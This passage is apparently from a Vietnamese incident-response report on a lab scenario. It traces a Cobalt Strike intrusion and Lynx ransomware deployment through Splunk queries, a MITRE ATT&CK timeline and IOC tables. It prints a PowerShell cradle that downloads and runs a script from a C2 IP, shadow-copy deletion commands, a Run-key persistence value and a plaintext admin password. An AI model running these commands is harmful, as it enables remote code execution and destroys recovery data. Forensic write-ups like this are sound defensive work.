index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:05:00" {F77947A5-1479-6980-8E04-000000009F03} EventCode=3
| stats min(_time) as Start max(_time) as End count by process_exec process_id DestinationIp DestinationPort
| eval RequestRate=count/((End-Start)), Start=strftime(Start, "%Y-%m-%d %H:%M:%S"), End=strftime(End, "%Y-%m-%d %H:%M:%S")
| table Start End RequestRate process_exec count process_id DestinationIp DestinationPort
```

![](images/image40.png)

Duy trì beaconing tới C2 server `54.93.78.216:80` với tần suất khoảng **3 request/giây** cho đến khi kết thúc.

#### 7.2. Các lệnh Discovery trên DC01

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:05:00" parent_process_id=3588 {F77947A5-1479-6980-8E04-000000009F03} EventCode=1
| table _time user IntegrityLevel process_id CommandLine parent_process_id parent_process_path
| sort _time EventRecordID
```

![](images/image41.png)

Beacon nhận và thực thi các lệnh sau (tất cả chạy dưới danh tính **domain.admin** với **Integrity Level = Medium**):

| Thời gian (UTC) | Lệnh (decoded) | Mục đích |
|---|---|---|
| 03:07:30 | `whoami /priv` | Kiểm tra Privilege của user domain.admin |
| 03:08:13 | `Start-Process cmd -Verb RunAs` | Khởi chạy 1 phiên cmd |
| 03:08:37 | `ps` | Liệt kê process - có thể là để kiểm tra xem phiên cmd đã khởi chạy chưa |
| 03:11:14 | `systeminfo` | Kiểm tra thông tin hệ thống DC |
| 03:11:27 | `netview \\DC0` | Kiểm tra shares trên DC |
| 03:11:41 | `nltest /dclist:uucorb.local` | Liệt kê toàn bộ DC trong domain |
| 03:11:47 | `whoami /groups` | Liệt kê các nhóm mà user domain.admin là thành viên |
| 03:11:54 | `net group "domain admins" /domain` | Liệt kê thành viên nhóm Domain Admins |

#### 7.3. Tạo Domain User

Vào **2026-02-02 03:13:35**, attacker khởi chạy `ServerManager.exe` (công cụ GUI dùng để cấu hình AD) với đặc quyền cao:

![](images/image42.png)

```spl
index=main source=WinEventLog:Security host="DC01" earliest="2/2/2026:03:13:30" latest="2/2/2026:03:21:00" EventCode=4720
| table _time SubjectLogonId, SubjectUserName, TargetUserName, TargetSid, SamAccountName, UserAccountControl
| sort _time EventRecordID
```

![](images/image43.png)

Vào **2026-02-02 03:15:18**, attacker tạo domain user **UNUCORB\welsam**.

```spl
index=main source=WinEventLog:Security host="DC01" earliest="2/2/2026:03:13:30" latest="2/2/2026:03:21:00" EventCode=4738
| table _time SubjectLogonId, SubjectUserName, TargetUserName, TargetSid, UserAccountControl, OldUacValue, NewUacValue
| sort _time EventRecordID
```

![](images/image44.png)

Chuyển trạng thái tài khoản `welsam` từ **Disabled** sang **Enabled** và cấu hình **mật khẩu không hết hạn**.

```spl
index=main source=WinEventLog:Security host="DC01" earliest="2/2/2026:03:13:30" latest="2/2/2026:03:21:00" EventCode=4728
| table _time SubjectLogonId, SubjectUserName, TargetUserName, TargetSid, MemberName, MemberSid
| sort _time EventRecordID
```

![](images/image45.png)

Attacker thêm user `welsam` vào nhóm **Domain Admins** và **RDP Users**, cấp cho user này đặc quyền quản trị domain và khả năng RDP vào máy.

### 8. Lateral Movement — DC01 → BACKUP-SERVER-0

Sau các hành động tạo user nhằm persistence trên DC01, attacker mở phiên RDP từ **DC01** sang **BACKUP-SERVER-0**, xác thực bằng domain account `domain.admin`:

![](images/image46.png)
![](images/image47.png)

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="BACKUP-SERVER-0" earliest="2/2/2026:03:20:00" EventCode=1
| table _time host user IntegrityLevel LogonId parent_process_guid parent_process_id parent_process_exec process_guid process_id CommandLine
| sort _time EventRecordID
```

![](images/image48.png)

Sau khi RDP thành công, attacker drop và thực thi beacon `systern.exe`. Sau đó (bắt đầu từ sau 4h cùng ngày), gửi các lệnh cho beacon systern nhằm kiểm tra thông tin ổ đĩa, xóa VSS trước khi triển khai ransomware:

| Thời gian (UTC) | Lệnh (decoded) | Mục đích |
|---|---|---|
| 04:02:56 | `Get-PSDrive -PSProvider FileSystem` | Liệt kê các ổ đĩa cục bộ và mạng mà PowerShell có thể truy cập thông qua FileSystem Provider |
| 04:03:00 | `Get-Volume` | Liệt kê các phân vùng logic và cung cấp thông tin chi tiết về hệ thống tệp, dung lượng, trạng thái của từng phân vùng |
| 04:03:05 | `Get-ChildItem C:\ -Directory` | Liệt kê tất cả thư mục nằm trực tiếp trong thư mục gốc C:\ |
| 04:03:08 | `Get-ChildItem C:\Users` | Liệt kê user profile |
| 04:03:13 | `Get-SmbShare` | Liệt kê SMB shares |
| 04:13:47 | `vssadmin delete shadows /all /quiet` | **Xóa toàn bộ Volume Shadow Copies** |
| 04:14:01 | `vssadmin delete shadows /for=C: /quiet` | Xóa VSS cho ổ C: |
| 04:14:35 | `vssadmin list shadows` | Xác nhận VSS đã bị xóa |
| 04:14:38 | `vssadmin list shadows /for=C:` | Xác nhận lần nữa cho ổ C: |
| 04:14:47 | `Get-WmiObject Win32_ShadowCopy` | Liệt kê Shadow Copy qua WMI |
| 04:15:12 | `Get-WmiObject Win32_ShadowCopy \| ForEach-Object { $_.Delete() }` | Xóa Shadow Copy qua WMI |

#### 8.1. Triển khai ransomware trên BACKUP-SERVER-0

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="BACKUP-SERVER-0" earliest="2/2/2026:03:20:00" EventCode=11 {16C8DACB-1862-6980-9D04-00000000B703} process_id=4184
| table _time TargetFilename
| sort _time EventRecordID
```

![](images/image49.png)

Vào **2026-02-02 04:29:17**, beacon drop ransomware `system recovery.exe` (đặt tên giả mạo một process phục hồi hệ thống) vào thư mục `C:\Users\domain.admin\Documents\`.

```spl
index=main source="wineventlog:security" host="BACKUP-SERVER-0" earliest="2/2/2026:03:20:00" EventCode=4688 "system recovery.exe"
| table _time SubjectUserName SubjectLogonId TokenElevationType ProcessId ParentProcessName NewProcessId CommandLine
```

![](images/image50.png)

Vào **2026-02-02 04:31:06**, ransomware được khởi chạy qua beacon với **Elevated Token** (TokenElevationType = 1937 — Type 2).

```spl
index=main host="BACKUP-SERVER-0" earliest="2/2/2026:03:20:00" "system recovery.exe" EventCode=7
| table _time ImageLoaded Hashes
```

![](images/image51.png)

**Hash của system recovery.exe:**

| Thuật toán | Hash |
|---|---|
| SHA1 | `672553C79DB2A3859A8EA216804D4FF8D2DED538` |
| MD5 | `7E851829EE37BC0CF65A268D1D1BAA7A` |
| SHA256 | `EAA0E773EB593B0046452F420B6DB8A47178C09E6DB0FA68F6A2D42C3F48E3BC` |
| IMPHASH | `B236E3A7E5FEC7DF716FB0039D0FCA72` |

Kết quả từ các nguồn threat intelligence xác nhận đây là ransomware thuộc họ **Lynx**:

![](images/image52.png)
![](images/image53.png)
![](images/image62.png)

### 9. Xóa VSS và triển khai ransomware

Sau khoảng 1 tiếng kể từ khi tạo user nhằm persistence, attacker gửi lệnh qua beacon `systern.exe` trên DC01 để kiểm tra ổ đĩa, xóa VSS và chuẩn bị triển khai ransomware:

| Thời gian (UTC) | Lệnh (decoded) | Mục đích |
|---|---|---|
| 04:12:21 | `Get-PSDrive -PSProvider FileSystem` | Liệt kê các ổ đĩa cục bộ và mạng mà PowerShell có thể truy cập thông qua FileSystem Provider |
| 04:12:24 | `Get-Volume` | Liệt kê các phân vùng logic và cung cấp thông tin chi tiết về hệ thống tệp, dung lượng, trạng thái của từng phân vùng |
| 04:12:24 | `Get-ChildItem C:\ -Directory` | Liệt kê tất cả thư mục nằm trực tiếp trong thư mục gốc C:\ |
| 04:12:28 | `Get-ChildItem C:\ -Directory -Recurse -ErrorAction SilentlyContinue` | Liệt kê đệ quy toàn bộ cấu trúc thư mục trên ổ C |
| 04:12:38 | `Get-SmbShare` | Liệt kê SMB shares |
| 04:12:38 | `Get-ChildItem C:\Users` | Liệt kê user profile |
| 04:15:37 | `Get-WmiObject Win32_ShadowCopy` | Liệt kê Volume Shadow Copies |
| 04:16:03 | `Get-WmiObject Win32_ShadowCopy \| ForEach-Object { $_.Delete() }` | Xóa toàn bộ Shadow Copies qua WMI |

#### 9.1. Triển khai ransomware trên DC01

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:04:00:00" {F77947A5-1479-6980-8E04-000000009F03} EventCode=11
| table _time ProcessId ProcessGuid Image TargetFilename
```

![](images/image60.png)

Drop ransomware `system recovery.exe` vào thư mục `C:\Users\domain.admin\Documents\` vào **2026-02-02 04:30:12**.

```spl
index=main source="wineventlog:security" host="DC01" earliest="2/2/2026:04:00:00" EventCode=4688 "system recovery.exe"
| table _time SubjectUserName SubjectLogonId TokenElevationType ProcessId ParentProcessName NewProcessId CommandLine
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:04:00:00" "system recovery.exe" EventCode=7
| table _time ImageLoaded Hashes
```

![](images/image61.png)
![](images/image65.png)

Ransomware được thực thi vào **2026-02-02 04:30:36**.

```spl
index=main source="xmlwineventlog:microsoft-windows-sysmon/operational" host="DC01" earliest="2/2/2026:04:00:00" EventCode=11 process_id=6964
| table _time Image TargetFilename
```

![](images/image63.png)

Ransomware drop **ransom note** vào các thư mục nằm dưới user profile trên DC01.

### 10. Lateral Movement — DC01 → FILE-SERVER-01

![](images/image54.png)

Vào 2026-02-02 04:17:07, attacker thành công RDP vào **FILE-SERVER-01** từ DC01 sử dụng credentials `domain.admin` trước khi triển khai ransomware trên DC01.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="FILE-SERVER-01" earliest="2/2/2026:04:00:00" EventCode=1 (0xa10a20 OR 0xa10c85)
| table _time host user IntegrityLevel LogonId parent_process_guid parent_process_id parent_process_exec process_guid process_id CommandLine
| sort _time EventRecordID
```

![](images/image55.png)

Vào **2026-02-02 04:34:51**, attacker mở trình duyệt `iexplore.exe` truy cập `http://share/` (nhiều khả năng là web server chia sẻ tài liệu nội bộ). Khoảng 3 phút sau, vào **2026-02-02 04:37:54**, attacker mở một phiên PowerShell thực thi lệnh:

```
powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://54.93.78.216/b'))"
```

Lệnh này tải script từ URL `http://54.93.78.216/b` và thực thi trực tiếp trong bộ nhớ qua `IEX`.

```spl
index=main host="FILE-SERVER-01" earliest="2/2/2026:04:37:50" EventCode=4104
| sort _time EventRecordID
```

![](images/image56.png)

Event 4104 (Script Block Logging) cho biết **script "b"** hoạt động tương tự script "a" (script mà thực thi qua dependency độc hại trên host PC01 ban đầu).

#### 10.1. Drop và thực thi ransomware trên FILE-SERVER-01

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="FILE-SERVER-01" earliest="2/2/2026:04:37:50" {025867D9-2A22-6980-6A06-00000000B703} EventCode=11
| table _time ProcessId ProcessGuid Image TargetFilename
```

![](images/image57.png)

Vào **2026-02-02 04:39:21**, ransomware `system recovery.exe` được drop vào thư mục `C:\Users\domain.admin\Documents\` trên file server bởi beacon PowerShell trên.

```spl
index=main source="WinEventLog:Security" host="FILE-SERVER-01" earliest="2/2/2026:04:00:00" EventCode=4688 Logon_ID=0xa10c85
| table _time user MandatoryLabel Logon_ID ProcessId ParentProcessName NewProcessId CommandLine
| sort _time EventRecordID
```

![](images/image58.png)

Ngay sau đó, vào **2026-02-02 04:39:27**, ransomware được thực thi.

```spl
index=main source="xmlwineventlog:microsoft-windows-sysmon/operational" host="FILE-SERVER-01" earliest="2/2/2026:04:39:00" EventCode=11 process_id=2796
| table _time Image TargetFilename
```

![](images/image59.png)

Ransomware drop **ransom note** vào các thư mục dưới user profile trên FILE-SERVER-01.

### 11. Kiểm tra Suricata

```spl
host="eve.json" 54.93.78.216
```

![](images/image64.png)

Trong log Suricata được cung cấp, **không ghi nhận event nào** liên quan tới IP C2 `54.93.78.216`.

# Incident Timeline - Poisoned PyTorch Lab


| Timestamp (UTC) | Tactic | Technique ID | Technique / Sub-technique | Bằng chứng liên quan |
|---|---|---|---|---|
| 2026-02-02 01:17:00–01:18:10 | Initial Access / Execution / Defense Evasion | T1195.001 / T1059.001 / T1564.003 | Supply Chain Compromise: Compromise Software Dependencies and Development Tools / Command and Scripting Interpreter: PowerShell / Hide Artifacts: Hidden Window | **PC01:** User `michelvic` chạy script `train.py` bằng Python từ terminal tích hợp trong VS Code. Hai process Python liên quan đến script huấn luyện và Jedi Language Server lần lượt khởi chạy PowerShell với cửa sổ ẩn để tải và thực thi mã từ `54.93.78.216:80/a` trong memory. Điều này phù hợp với kịch bản dependency Python bị đầu độc và được nạp trong cả hai ngữ cảnh. PowerShell beacon sau đó duy trì kết nối tới C2 để nhận và thực thi lệnh. |
| 2026-02-02 01:24:24–01:35:18 | Discovery | T1082 / T1680 / T1033 / T1069 / T1087.001 / T1069.001 / T1069.002 / T1083 / T1049 / T1016 | System Information Discovery / Local Storage Discovery / System Owner/User Discovery / Permission Groups Discovery / Account Discovery: Local Account / Permission Groups Discovery: Local Groups / Permission Groups Discovery: Domain Groups / File and Directory Discovery / System Network Connections Discovery / System Network Configuration Discovery | **PC01:** Attacker gửi hàng loạt lệnh tới PowerShell beacon nhằm thu thập thông tin hệ thống, user accounts, group memberships, access token privileges, bản vá đã cài đặt, ổ đĩa, cấu hình mạng và các kết nối đang hoạt động. |
| 2026-02-02 01:37:58–01:39:25 | Command and Control / Execution | T1105 / T1059.001 | Ingress Tool Transfer / Command and Scripting Interpreter: PowerShell | **PC01:** PowerShell beacon drop script `troublshoot.ps1` vào thư mục `C:\Users\michelvic\AppData\Local\`. Attacker thử thực thi script hai lần nhưng đều thất bại do sử dụng tiền tố `.\` không phù hợp trước đường dẫn tuyệt đối. |
| 2026-02-02 01:43:45–01:45:32 | Discovery | T1482 / T1518.001 / T1007 | Domain Trust Discovery / Software Discovery: Security Software Discovery / System Service Discovery | **PC01:** Attacker tiếp tục sử dụng PowerShell beacon để liệt kê domain trusts, kiểm tra trạng thái Windows Defender, các Windows services và cấu hình Windows Firewall. |
| 2026-02-02 01:47:22–01:48:32 | Command and Control / Defense Evasion / Persistence | T1105 / T1218.011 / T1547.001 | Ingress Tool Transfer / System Binary Proxy Execution: Rundll32 / Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder | **PC01:** PowerShell beacon drop Cobalt Strike payload `updlate.dll` vào `C:\Users\michelvic\AppData\Roaming\`, sau đó sử dụng `rundll32.exe` để thực thi hàm export `StartW`. Attacker đồng thời tạo Registry Run Key `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater` nhằm tự động thực thi DLL mỗi khi user `michelvic` đăng nhập. |
| 2026-02-02 01:50:35–01:55:03 | Discovery | T1057 / T1007 / T1083 | Process Discovery / System Service Discovery / File and Directory Discovery | **PC01:** Attacker gửi lệnh tới Cobalt Strike beacon `updlate.dll` nhằm liệt kê các process và services đang hoạt động, kiểm tra WSL và tìm kiếm hai executable `bash.exe`, `wsl.exe`. |
| 2026-02-02 01:55:43–02:02:09 | Execution / Discovery / Credential Access / Privilege Escalation / Command and Control | T1059.004 / T1033 / T1552.003 / T1548.003 / T1095 | Command and Scripting Interpreter: Unix Shell / System Owner/User Discovery / Unsecured Credentials: Shell History / Abuse Elevation Control Mechanism: Sudo and Sudo Caching / Non-Application Layer Protocol | **PC01:** Attacker sử dụng WSL để thực thi lệnh Linux bao gồm: kiểm tra danh tính user, dọc tệp `.bash_history` và thử thực thi lệnh dưới quyền root. Sau đó, attacker thực hiện ba lần thử thiết lập UDP reverse shell tới `18.197.226.152:4242`. |
| 2026-02-02 02:02:39 | Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files | **PC01:** Attacker tìm kiếm các tệp cấu hình tự động triển khai Windows (Unattend/Sysprep) mà có thể chứa credentials, điều tra sau đó cho thấy attacker có thể đã đánh cắp được credentials hợp lệ của domain.admin từ tệp C:\Windows\Panther\Unattend.xml |
| 2026-02-02 02:10:15–02:12:50 | Command and Control / Execution | T1105 / T1059.001 | Ingress Tool Transfer / Command and Scripting Interpreter: PowerShell | **PC01:** Cobalt Strike beacon tiếp tục drop các script `troubelshoot.ps1` và `troubleshoot.ps1` vào thư mục AppData\Roaming. Hai lần thử thực thi đều thất bại do lỗi cú pháp đường dẫn tương tự giai đoạn trước. |
| 2026-02-02 02:13:24–02:15:11 | Persistence | T1053.005 | Scheduled Task/Job: Scheduled Task | **PC01:** Attacker cố gắng tạo Scheduled Task tên `Chroom Updates` nhằm thực thi `updlate.dll` qua `rundll32.exe` với credentials của `domain.admin`. Tuy nhiên, quá trình đăng ký task đã thất bại. |
| 2026-02-02 03:01:09 | Lateral Movement | T1021.001 / T1078.002 | Remote Services: Remote Desktop Protocol / Valid Accounts: Domain Accounts | **DC01:** Windows Security Event ID 4624 ghi nhận attacker RDP thành công vào DC01 sử dụng credentials của `domain.admin`  |
| 2026-02-02 03:02:06–03:05:29 | Command and Control / Execution | T1105 / T1071.001 | Ingress Tool Transfer / Application Layer Protocol: Web Protocols | **DC01:** Sau khi truy cập qua RDP, attacker drop Cobalt Strike payload `systern.exe` vào `C:\Windows\Temp\` và thực thi hai lần lúc 03:02:29, 03:03:11. Hai process ban đầu kết thúc sau một khoảng thời gian ngắn. Sau đó, attacker tiếp tục drop một phiên bản `systern.exe` khác và thực thi lúc 03:05:29. Process này duy trì kết nối tới C2 `54.93.78.216:80` để nhận lệnh và kết thúc vào 04:52:33. |
| 2026-02-02 03:07:30–03:11:54 | Discovery | T1057 / T1082 / T1135 / T1018 / T1069 / T1069.002 | Process Discovery / System Information Discovery / Network Share Discovery / Remote System Discovery / Permission Groups Discovery / Permission Groups Discovery: Domain Groups | **DC01:** Attacker gửi lệnh cho Cobalt Strike beacon `systern.exe` để thực hiện discovery: kiểm tra privileges gán cho domain.admin, liệt kê process, thông tin hệ thống, network shares, các DC tồn tại trong domain và thành viên nhóm Domain Admins. |
| 2026-02-02 03:15:18 | Persistence / Privilege Escalation | T1136.002 / T1098.007 | Create Account: Domain Account / Account Manipulation: Additional Local or Domain Groups | **DC01:** Attacker sử dụng công cụ quản trị AD (ServerManager.exe) để tạo domain account `UNUCORB\welsam` và thêm user này vào nhóm Domain Admins và RDP Users. |
| 2026-02-02 03:20:19 | Lateral Movement / Command and Control | T1021.001 / T1078.002 / T1105 | Remote Services: Remote Desktop Protocol / Valid Accounts: Domain Accounts / Ingress Tool Transfer | **DC01 -> BACKUP-SERVER-0:** Attacker khởi chạy `mstsc.exe` trên DC01 và thiết lập phiên RDP tới BACKUP-SERVER-0 bằng tài khoản `domain.admin`. Sau khi truy cập, attacker triển khai và thực thi Cobalt Strike beacon `systern.exe` trên backup server, tạo điều kiện để điều khiển máy từ xa và thực hiện các hành động tiếp theo. |
| 2026-02-02 04:02:56-04:16:03 | Discovery / Impact | T1680 / T1083 / T1135 / T1490 | Local Storage Discovery / File and Directory Discovery / Network Share Discovery / Inhibit System Recovery | **DC01 và BACKUP-SERVER-0:** Trong khoảng thời gian này, trên cả 2 host, attacker gửi lệnh cho beacon systern.exe nhằm xác định những vị trí lưu trữ dữ liệu có thể bị ảnh hưởng trong giai đoạn ransomware hoạt động và xóa VSS nhằm cản trở khả năng khôi phục dữ liệu trước khi triển khai ransomware. |
| 2026-02-02 04:17:07 | Lateral Movement / Command and Control | T1021.001 / T1078.002 | Remote Services: Remote Desktop Protocol / Valid Accounts: Domain Accounts | **DC01 -> FILE-SERVER-01:** Attacker RDP vào fileserver từ DC01 |
| 2026-02-02 04:29:17-04:30:36 | Impact | T1486 | Data Encrypted for Impact | **DC01 và BACKUP-SERVER-0:** Attacker drop và thực thi Ransomware |
| 2026-02-02 04:34:51-04:37:54 | Execution / Command and Control | T1059.001 / T1105  | Command and Scripting Interpreter: PowerShell / Ingress Tool Transfer | **FILE-SERVER-01:** Sau khi truy cập qua RDP, attacker mở Internet Explorer truy cập web share nội bộ qua url `http://share/` lúc 04:34:51. Đến 04:37:54, attacker khởi chạy PowerShell để tải và thực thi script từ `http://54.93.78.216/b`, scrip này đóng vai trò như beacon nhận lệnh từ c2 server |
| 2026-02-02 04:39:21-04:39:27 | Impact | T1486 | Data Encrypted for Impact | **FILE-SERVER-01:** Attacker drop và thực thi Ransomware |

## IOC (Indicators of Compromise)

### Network

| Indicator | Loại | Mô tả |
|---|---|---|
| `54.93.78.216:80` | IP (C2) | Cobalt Strike C2 server |
| `18.197.226.152:4242` | IP | Reverse shell target |
| `http://54.93.78.216:80/a` | URL | PowerShell beacon script "a" |
| `http://54.93.78.216/b` | URL | PowerShell beacon script "b" |
| `10.10.6.81` | IP | Nguồn RDP tới DC01 |

### Files

| Tệp | Hash (SHA256) | Ghi chú |
|---|---|---|
| `updlate.dll` | `0829B7E5ABE2BAA6D7D001D4B69221D273D377C5E359E7A9C44F4D7A8EB214A0` | Cobalt Strike Beacon DLL |
| `systern.exe` (v1) | `B606D3E4F00D6AE1FC31910ECFB6C9ACB091F98FE345E6E6111B6FECB705386F` | Cobalt Strike Beacon EXE |
| `systern.exe` (v2) | `60D2BFE7D74921FAB568B3203AC64BC7CE3FF5933DEFB697EABAC102AD7BF6E1` | Cobalt Strike Beacon EXE (phiên bản khác) |
| `system recovery.exe` | `EAA0E773EB593B0046452F420B6DB8A47178C09E6DB0FA68F6A2D42C3F48E3BC` | Lynx Ransomware |
| `troublshoot.ps1` | — | Script PS1 drop bởi beacon (chưa thực thi thành công) |
| `troubleshoot.ps1` | — | Script PS1 drop bởi beacon (chưa thực thi thành công) |
| `troubelshoot.ps1` | — | Script PS1 drop bởi beacon (chưa thực thi thành công) |

### Named Pipes (Cobalt Strike)

| Pipe Name | Host |
|---|---|
| `MSSE-8557-server` | PC01 |
| `MSSE-725-server` | DC01 |

### Registry

| Key | Value |
|---|---|
| `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\Updater` | `rundll32.exe "C:\Users\michelvic\AppData\Roaming\updlate.dll",StartW` |

### Accounts

| Account | Mô tả |
|---|---|
| `domain.admin` / `aduserad@26` | Domain admin |
| `welsam` | Domain user |
